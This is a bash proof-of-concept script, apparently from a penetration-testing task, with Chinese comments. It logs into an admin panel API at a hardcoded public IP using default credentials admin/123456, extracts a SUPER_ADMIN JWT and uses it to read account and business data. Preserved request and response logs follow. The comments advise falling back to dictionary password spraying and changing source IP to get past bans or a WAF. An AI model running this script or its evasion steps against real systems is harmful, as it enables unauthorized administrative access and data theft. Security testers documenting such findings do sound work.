#!/usr/bin/env bash
# 管理后台 /api/auth/admin/login 默认口令 admin/123456 → SUPER_ADMIN JWT
# 来源：task#19 finding_id=101（2026-11-04 本机 macOS curl 实测，status=confirmed）
#       task#20 finding_id=102 独立复测（2026-11-04 15:17 UTC，ARTEX 执行机 curl，verified）
#
# 前置条件：
#   - 目标 http://<TARGET>:8085 可达；
#   - 登录接口 /api/auth/admin/login 位于 /api/auth/ 免认证白名单内，无需任何凭据即可调用；
#   - 无验证码、无失败锁定/限速（两次实测均直接命中）；
#   - admin 账号存在且未修改出厂默认口令 admin/123456。
#
# 失败时的常见原因：
#   - code!=200 / message 提示凭据错误 → 默认口令已被修改，换字典做在线喷洒（注意先确认无频控）；
#   - 响应要求验证码/图形码字段 → 接口加了校验，本打法不适用；
#   - 403/连接重置 → 目标有 IP 封禁或 WAF，换出口再试。

TARGET="${1:-203.195.240.231:8085}"

# 步骤 1：默认口令登录，拿 SUPER_ADMIN JWT
# 判据：HTTP 200 且 {"code":200,"message":"操作成功","data":{"access_token":"eyJ...","admin":{"role":"SUPER_ADMIN","id":1,"username":"admin"}}}
curl -s -X POST "http://${TARGET}/api/auth/admin/login" \
  -H 'Content-Type: application/json' \
  -d '{"username":"admin","password":"123456"}'

# 步骤 2：自动提取 access_token 并验证管理面可达（越权面覆盖全部 /api/admin/*）
# 判据：{"code":200,"data":{"id":1,"username":"admin","real_name":"超级管理员","role":"SUPER_ADMIN"}}
TOKEN=$(curl -s -X POST "http://${TARGET}/api/auth/admin/login" \
  -H 'Content-Type: application/json' \
  -d '{"username":"admin","password":"123456"}' \
  | python3 -c 'import sys,json; print(json.load(sys.stdin)["data"]["access_token"])')

curl -s -H "Authorization: Bearer ${TOKEN}" "http://${TARGET}/api/admin/me"

# 步骤 3（task#20 复验新增）：读业务数据确认权限真实可用
# 判据：HTTP 200 {"code":200,"data":{"total_members":0,"today_sales":{...}}} —— 管理权限可读业务数据
curl -s -H "Authorization: Bearer ${TOKEN}" "http://${TARGET}/api/admin/summary"

# 步骤 4（task#20 复验新增）：未授权对照，证明数据非匿名可得
# 判据：{"code":401,"message":"未登录或登录已过期"} —— 无令牌即被拒
curl -s "http://${TARGET}/api/admin/me"

# ---- 原始请求/回显（实测留存）----
# POST /api/auth/admin/login HTTP/1.1
# Host: <TARGET>
# Content-Type: application/json
#
# {"username":"admin","password":"123456"}
# → HTTP/1.1 200
# {"code":200,"message":"操作成功","data":{"access_token":"eyJhbGciOiJIUzUxMiJ9...","admin":{"role":"SUPER_ADMIN","id":1,"username":"admin"}}}
#
# GET /api/admin/me HTTP/1.1
# Host: <TARGET>
# Authorization: Bearer eyJhbGciOiJIUzUxMiJ9...
# → HTTP/1.1 200
# {"code":200,"data":{"id":1,"username":"admin","real_name":"超级管理员","role":"SUPER_ADMIN"}}
#
# ---- task#20 finding_id=102 复验补充（2026-11-04 15:17 UTC，ARTEX 执行机 curl）----
# 登录响应完整结构：data.access_token（expires_in=86400，24h）+ data.refresh_token（30 天）+ data.admin{role:SUPER_ADMIN, real_name:超级管理员, id:1, username:admin}
# GET /api/admin/summary（Bearer）→ HTTP 200 {"code":200,"data":{"total_members":0,"today_sales":{...}}}
# 未授权对照（不带 Authorization）→ {"code":401,"message":"未登录或登录已过期"}
# 判据链：弱口令登录成功 + 令牌鉴权通过 + 业务数据可读 + 无令牌被拒，四点齐全即判定 SUPER_ADMIN 权限失陷。